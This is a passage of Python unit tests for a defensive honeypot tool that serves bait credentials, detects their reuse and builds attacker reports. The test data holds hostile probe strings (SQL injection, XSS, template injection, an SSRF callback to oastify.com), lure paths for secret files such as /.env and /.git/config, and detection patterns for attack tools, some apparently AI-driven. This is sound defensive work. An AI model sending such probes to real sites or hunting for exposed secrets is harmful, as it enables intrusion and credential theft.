        bodies = (b'email=ana%40corp.test&password=S3gredo', b'{"username":"ana","password":"S3gredo"}', b'{"user":{"senha":"S3gredo"}}', b'S3gredo', b'S3gredo=1&ana@corp.test=2', b'username=ana&password=S3gredo',
                  b'--x\r\nContent-Disposition: form-data; name="p"\r\n\r\nS3gredo\r\n--x--')
        self.ask(*(('POST', '/login', {}, b) for b in bodies[:4] + bodies[5:]), ('GET', '/login?email=ana@corp.test&senha=S3gredo', {'Authorization': 'Bearer S3gredo', 'Cookie': 'sid=S3gredo'}, b''))
        self.ask(('POST', '/login', {}, f'username={self.scene.secret(A)["account"]}&password=S3gredo'.encode()))
        self.assertEqual(self.last()['tried'], self.scene.secret(A)['account'])
        text = self.diary.file.read_text()
        self.assertEqual(len(text.splitlines()), 8)
        for secret in ('S3gredo', 'corp.test', '"ana"'):
            self.assertNotIn(secret, text)
        self.assertEqual(self.diary.file.stat().st_mode & 0o077, 0)

    def test_the_bait_is_recognised_wherever_it_is_sent(self):
        s = self.scene.secret(A)
        pair = base64.b64encode(f'{s["account"]}:{s["password"]}'.encode()).decode()
        for request, how in ((('POST', '/api/v1/status', {}, json.dumps(dict(user=dict(name='x', secret=s['password']))).encode()), 'form'),  # a language model did this
                             (('GET', '/nothing/here', {'Authorization': f'Basic {pair}'}, b''), 'token'), (('GET', '/', {'Authorization': s['token']}, b''), 'token'),
                             (('GET', '/api/v1/orders?token=' + s['token'].replace('_', '%5F'), {}, b''), 'form'), (('POST', '/login', {}, f'username=admin&password={s["password"]}'.encode()), 'form')):
            self.ask(request)
            self.assertEqual((self.last().get('used'), self.last().get('via')), (s['account'], how), request)
        for request in (('GET', '/', {'Authorization': 'Basic !!!'}, b''), ('GET', '/', {'Authorization': 'Basic abcde'}, b''), ('GET', '/', {'Referer': 'http://x/?' + s['token']}, b''),
                        ('POST', '/login', {}, f'username={s["account"]}&password=guess'.encode()), ('POST', '/x', {}, b'\xff\x00')):
            self.ask(request)
            self.assertNotIn('used', self.last(), request)
        self.assertNotIn(s['password'], self.diary.file.read_text())

    def test_the_last_proxy_wins(self):
        self.ask(('GET', '/', [('X-Forwarded-For', '6.6.6.6'), ('X-Forwarded-For', A), ('Connection', 'close')], b''))
        self.assertEqual(self.last()['client'], A)

    def test_not_a_wildcard(self):
        status, headers, _ = self.get('/zzz-nonexistent')
        self.assertEqual((status, headers['Server']), (404, 'nginx'))

    def test_it_survives_nonsense(self):
        r = random.Random(4)
        junk = [b'[' * 60000, b'{"username":1}', b'{"username":"\\ud800"}', b'&' * 5000, b'a=1&' * 200] + [bytes(r.randrange(256) for _ in range(200)) for _ in range(20)]
        self.assertEqual({s for s, *_ in self.ask(*(('POST', '/login', {}, b) for b in junk))}, {401})
        self.assertEqual(self.ask(('POST', '/login', {'Content-Length': 10 ** 9}, b''))[0][0], 413)
        self.ask(('GET', '/', {'Content-Length': 'x'}, b''), ('BAD', '', {}, b''), ('GET', '/' + 'a' * 20000, {}, b''))
        self.assertEqual(self.get('/login')[0], 200)

    def test_the_diary_is_bounded(self):
        d = snare.Diary(self.dir / 'small', most=1000)
        for _ in range(200):
            d.write(x='y' * 50)
        self.assertLess(d.file.stat().st_size + Path(f'{d.file}.old').stat().st_size, 2300)

    def test_sigma(self):
        self.assertIn(self.scene.secret(A)['account'][:-8], snare.sigma(self.scene))


class Studying(Folder):
    def study(self, rows, who=A, language='en', diary=(), **k):
        return study([rows] if isinstance(rows[0], str) else rows, who, DEFAULT_LURES, diary=diary, language=language, **k)

    def test_what_it_did_in_order(self):
        rows = [row('/', t=0), row('/.env', t=1), row('/wp-login.php', t=2, status=404), row('/x.php', t=3, status=404), row('/login', t=4, method='POST', status=401), row('/api/a', t=5),
                row("/s?q=1'+or+1=1", t=900), row('/gone', t=901, status=404)]
        text = self.study(rows)
        places = [text.index(x) for x in ('read what the site publishes, 1x: `/`', 'looked for files with secrets, 1x', 'tried parts of WordPress, 1x', 'programs that may have been left behind, 1x', 'tried to log in, 1x', 'explored the API, 1x',
                                          '*Pause of 15 min*', 'sent attack text in the address, 1x', 'names that do not exist, 1x', 'T1190')]
        self.assertEqual(places, sorted(places))
        self.assertIn('8 requests in 15 min', text)
        self.assertIn('4 served, 4 refused', text)
        for language in ('en', 'pt'):
            self.assertEqual(WORDS[language].keys(), WORDS['en'].keys())
            self.assertIn('T1595.002', self.study(rows, language=language, full=True))
        self.assertIn('## Every request', self.study(rows, full=True))

    def test_nothing_is_left_in_english(self):
        plain = {'declared_tool', 'lure_touched', 'bait_used', 'impossible_value', 'unsigned_token'}  # only a name or a path
        self.assertEqual({d.__name__ for d in DETECTORS} - plain, set(DETAILS))
        said = {}
        many = lambda paths, n=1, **k: [row(p, t=i * n, **k) for i, p in enumerate(paths)]
        crowd = [row('/', client=f'9.9.{i}.1', sec_fetch_site='none') for i in range(40)]
        for rows, k in ((crowd + many(['/a'] * 12, sec_fetch_site=''), {}), (many(['/', '/'], agent='Googlebot') + many(['/'], agent='bingbot'), {}), ([row('/', agent='Googlebot')] + [row('/', agent=CHROME + x) for x in 'ab'], {}),
                        ([row('/', agent=a, tls='t13', t=i) for i, a in enumerate(('curl/8', 'wget/1', 'nuclei'))], {}), (many([f'/x{i}' for i in range(30)], status=404), {}),
                        (many(['/a.php', '/.svn/x', '/b.php', '/x.sql', '/pma/'], status=404), {}), (many([f'/{x}' for x in ('old', 'new', 'bak', 'test', 'demo', 'dev', 'tmp', 'copy')], status=404), {}),
                        (many(['/openapi.json', '/api/a', '/api/b', '/api/c']), {}), ([row(f'/n/{i}', t=i * 9 + j, method=m) for i in range(3) for j, m in enumerate(('PUT', 'GET'))], {}), (many(['/?q=<script>', '/?q={{7*7}}']), {}),
                        (many(["/i?a=5'", "/i?a=5''", '/i?a=5"']), {}), (many(['/?u=http://abc.oastify.com/']), {}), (many(['/buy'] * 15, .01, method='POST'), {}), (many(['/login'] * 20, method='POST', status=401), {}), (many([f'/o/{i}' for i in range(100)]), {}),
                        (many(['/.env', '/.env.bak', '/.env.old', '/.git/HEAD', '/.git/config']), {}), ([row('/')], dict(reported=[A])),
                        ([row(f'/t/{b}', t=b * 30 + i * .5) for b in range(10) for i in range(2 + b % 3)], {})):
            said.update({e['signal']: e for f in hunt(rows, **k)['findings'] if f['client'] == A for e in f['evidence']})
        self.assertEqual(set(DETAILS) - set(said), set())
        for name, e in said.items():
            self.assertEqual(told(e, 'en'), e['detail'])
            if name in DETAILS:
                self.assertNotEqual(told(e, 'pt'), e['detail'], name)
                self.assertNotRegex(told(e, 'pt'), r'\b(?:within|paths|says|and|the|none|hidden|requests|refused)\b', name)
        trick = dict(signal='lure_touched', detail='5 different ones within 8 s')
        self.assertEqual(told(trick, 'pt'), trick['detail'])  # the visitor wrote it
        odd = dict(signal='collects_lures', detail='5 different ones within 8 s, and something new')
        self.assertEqual(told(odd, 'pt'), odd['detail'])  # better in English than cut
        source = (ROOT / 'arapuca/hunt.py').read_text()
        reasons = re.findall(r"return '([^']+)'", source[source.index('def why_not_hold'):source.index('def origin_is_reliable')])
        self.assertEqual(set(reasons) - {'not hostile'}, set(REASONS))

    def test_the_report_says_who_decides(self):
        lures = ('/.env', '/.env.bak', '/.env.old', '/.git/HEAD', '/.git/config')
        for agent, pt, en in (('ureq/2', 'Isolamento: permitido', 'Quarantine: allowed'), (CHROME, 'precisa de uma pessoa, uma página poderia', 'needs a person, a web page could')):
            rows = [row(p, t=i, agent=agent) for i, p in enumerate(lures)]
            self.assertIn(pt, self.study(rows, language='pt'))
            self.assertIn(en, self.study(rows))
        text = self.study([row('/.env', status=404)], language='pt')
        self.assertIn(': 1 pedido, 2026', text)
        self.assertIn('0 atendidos, 1 recusado\n', text)
        self.assertNotIn('Isolamento', text)
        rows = [row(f'/{i}', t=i * .3) for i in range(30)] + [row('/z', t=9009)]
        for language, short, long in (('en', '0.3 s', '2.5 h'), ('pt', '0,3 s', '2,5 h')):
            text = self.study(rows, language=language)
            self.assertIn(short, text)
            self.assertIn(long, text)

    def test_what_the_defence_did(self):
        entry = lambda t, **k: dict(when=NOON + t, client=A, method='GET', target='/.env', status=200, agent='curl/8', **k)
        rows, section = [row('/.env', agent='curl/8')], lambda text: text.split('(MITRE Engage)')[1].split('## Is it alone?')[0]
        text = section(self.study(rows))
        self.assertIn('| EAC0003 System Activity Monitoring | requests read: 1 | Expose |', text)
        self.assertNotIn('EAC0005', text)  # nothing says that a bait answered
        text = section(self.study(rows, diary=[entry(0, bait='.env', given='x-sync-12345678')]))
        self.assertIn('| EAC0005 Lures | answers from the bait: 1 | Expose |', text)
        self.assertNotIn('came back', text)
        self.assertNotIn('EAC0020', text)
        text = section(self.study(rows, diary=[entry(0, bait='.env', given='x-sync-12345678'), entry(9, used='x-sync-12345678', via='token')]))
        self.assertIn('a false password came back', text)
        self.assertIn('| EAC0020 Isolation | allowed | Affect |', text)
        self.assertIn('| EAC0005 Lures | respostas da isca: 1 | Expor |', self.study(rows, language='pt', diary=[entry(0, bait='.env')]))

    def test_who_passed_the_password_on(self):
        entry = lambda client, t, **k: dict(when=NOON + t, client=client, method='GET', target='/.env', status=200, agent='curl/8', **k)
        new, old = 'x-sync-12345678', 'x-sync-12345'
        rows = [row('/.env', client=c, t=t, agent='curl/8') for c, t in ((A, 0), ('9.9.9.9', 1))]
        for account, want, never in ((new, 'Given before to: 9.9.9.9.', '7.7.7.7'), (old, 'Everybody was given this old password', '7.7.7.7')):
            diary = [entry('9.9.9.9', 1, given=account), entry('7.7.7.7', 5000, given=account), entry('5.5.5.5', 90, used=account, via='token')] + [entry('6.6.6.6', 2, given=account)] * (account == old)
            text = self.study(rows, '5.5.5.5', diary=diary)  # known only to the snare
            self.assertIn(want, text)
            self.assertNotIn(never, text.split('## Is it alone?')[0])  # given later: cannot have passed it on
        text = self.study(rows, diary=[entry(A, 0, given=new), entry(A, 60, used=new, via='token')])
        self.assertIn('USED a bait password at 2026-01-01 12:01:00**, 60 s later', text)
        text = self.study(rows, diary=[entry(A, 0, used=new, via='token'), entry(A, 50, used=new, via='token'), entry(A, 60, given=new)])
        self.assertIn('12:00:00**, which this address had not been given before', text)  # the first use counts, and it came before the gift
        self.assertIn('Did not use it', self.study(rows, diary=[entry(A, 0, given=new)]))
        self.assertIn('Was given no bait', self.study(rows))

    def test_nothing_private_is_published(self):
        rows = [row(p, client=c, t=i, status=404) for c in (A, '9.9.9.9') for i, p in enumerate(f'/{x}.php' for x in 'abcdef')] + [row(f'/?from={A}&u=x-sync-12345678', t=9)]
        diary = [dict(when=NOON, client='9.9.9.9', method='GET', target='/.env', status=200, agent='', given='x-sync-12345678'), dict(when=NOON + 9, client=A, method='GET', target='/', status=200, agent='', used='x-sync-12345678', via='form')]
        text = self.study(rows, diary=diary, full=True, publish=True)
        for secret in (A, '9.9.9.9', 'x-sync'):
            self.assertIn(secret, self.study(rows, diary=diary, full=True))
            self.assertNotIn(secret, text)

    def test_what_the_attacker_writes_is_harmless(self):
        text = self.study([row('/a`|<b>[x](http://evil)\x1b[31m', agent='\x1b]0;x\x07`|<script>')], full=True)
        for bad in ('\x1b', '\x07', '<b>', '<script>', '[x]('):
            self.assertNotIn(bad, text)

    def test_one_request_in_two_logs_counts_once(self):
        rows = [row('/.env', t=i * 60) for i in range(3)]
        self.assertIn(': 3 requests', self.study([rows, [row('/.env', t=i * 60 + 2) for i in range(3)]]))
        self.assertIn(': 6 requests', self.study(rows + [row('/.env', t=i * 60 + 2) for i in range(3)]))  # one log: really six
        self.assertIn(': 6 requests', self.study([[row('/x', t=900)], rows + [row('/.env', t=1), row('/.env', t=2)]]))
        self.assertIn(': 5 requests', self.study([rows, [row('/.env', t=0), row('/.env', t=1), row('/.env', t=300)]]))

    def test_the_command(self):
        log = self.dir / 'log'
        log.write_text(row(BOTH, agent='curl/8') + '\n' + row('/', client='1.1.1.1') + '\n')
        code, out, _ = command('study', log)
        self.assertEqual((code, A in out, '1.1.1.1' in out.replace('1 worth', '')), (0, True, False))
        self.assertIn('hostil', command('study', log, '--who', A, '--language', 'pt')[1])
        self.assertEqual(command('study', log, '--who', '3.3.3.3')[0], 4)
        self.assertEqual(command('study', log, '--diary', self.dir / 'none')[0], 4)


class Edge(unittest.TestCase):
    def test_patterns(self):
        for p, yes, no in ((edge.MANUALS, ('/openapi.json', '/api/openapi.json', '/v3/api-docs', '/v3/api-docs/x', '/swagger-ui.html', '/swagger/index.html', '/a/b.js.map', '/openapi.yaml'), ('/', '/blog/swagger', '/redocly', '/api/v1')),
                           (edge.LURES, ('/.env', '/.git/config', '/backup', '/backup/x/y'), ('/.environment', '/backups', '/a/.env')),
                           (edge.TOOLS, ('artex-agent', 'Mozilla/5.0 ARTeX', 'norma/0.4', 'CyberStrikeAI/1.7'), ('Cartexplorer/1', 'normandy', CHROME))):
            for s in yes:
                self.assertRegex(s, re.compile(p, re.I))
            for s in no:
                self.assertNotRegex(s, re.compile(p, re.I))

    def test_the_snare_answers_every_lure(self):
        scene = snare.Scene(b'key')
        s = snare.Snare(scene, None)
        for p in DEFAULT_LURES:
            self.assertRegex(p, edge.LURES)
            for spelling in (p, p.upper(), '/' + p):
                status, text, _, _, notes = s.answer('GET', tidy(spelling), {}, b'', A)
                self.assertEqual((status, 'bait' in notes), (200, True), spelling)
                self.assertEqual(scene.secret(A)['password'] in text, 'given' in notes, spelling)
                self.assertEqual('given' in notes, p != '/.git/HEAD', spelling)
        for p in ('/.env.example.txt', '/.git/HEADER', '/.envrc', '/x/.git/HEAD'):
            self.assertNotRegex(p, edge.LURES)


class Machines(Folder):
    def test_inspect(self):
        want = {'/var/www/dev/i7001.php': 'medium', '/var/www/sys/zz70012b.php': 'high', '/srv/node_modules/x/photo.php': 'high', '/opt/artex': 'medium'}
        innocent = ['/proc/9/i7001.php', '/srv/cortexlib.py', '/srv/index.php', '/srv/i7.php']
        for place in [*want, *innocent]:
            file = self.dir / place.strip('/')
            if place == '/opt/artex':
                file = file / 'readme'
            os.makedirs(file.parent, exist_ok=True)
            file.write_bytes(b'<?php # X-ARTX-KEY' if file.name == 'photo.php' else b'nothing here')
        found, _, finished = inspect(self.dir)
        self.assertEqual(({f['path']: f['level'] for f in found}, finished), (want, True))
        self.assertFalse(inspect(self.dir, seconds=-1)[2])
        self.assertEqual(command('inspect', '--root', self.dir / 'srv' / 'index.php', '--seconds', -1)[0], 2)

    def test_gateway(self):
        tools = [dict(type='function', function=dict(name=n)) for n in ('record_fact', 'mcp__x__add_intent', 'prove_goal')]
        self.assertEqual(check(json.dumps(dict(tools=tools, metadata=dict(user='u1'))))['owner'], {'user': 'u1'})
        self.assertIsNone(check(json.dumps(dict(messages=[dict(content='what is ARTEX?')], tools=[dict(name='search')]))))
        self.assertRaises(ValueError, check, '[' * 100000)


class Everything(Folder):
    def test_from_log_to_quarantine(self):
        log, report = self.dir / 'log', self.dir / 'r.json'
        log.write_text(row(BOTH, agent='curl/8', t=time.time() - NOON) + '\n' + row(BOTH, client='1.1.1.1', t=time.time() - NOON) + '\n')
        code, out, _ = command('hunt', log, '--json')
        self.assertEqual(code, 1)
        report.write_text(out)
        self.assertEqual(command('hold', report, '--folder', self.dir / 'q', '--apply')[0], 0)
        self.assertEqual((self.dir / 'q' / 'held.txt').read_text(), A + '\n')
        self.assertIn('released', command('release', A, '--folder', self.dir / 'q')[1])
        self.assertEqual(command('hunt', self.dir / 'missing')[0], 4)
        log.write_text('junk\n' * 5)
        self.assertEqual(command('hunt', log)[0], 2)

    def test_documents(self):
        for f in ROOT.rglob('*.md'):
            text = f.read_text(encoding='utf-8')
            for link in re.findall(r'\]\(([^)#\s]+)', re.sub(r'```.*?```', '', text, flags=re.S)):
                if not re.match(r'\w+:', link):
                    self.assertTrue((f.parent / link).exists(), (f.name, link))
            for c in re.findall(r'python3 -m arapuca (\w+)', text):
                self.assertIn(c, cli.parser()._subparsers._group_actions[0].choices, f.name)


if __name__ == '__main__':
    unittest.main()
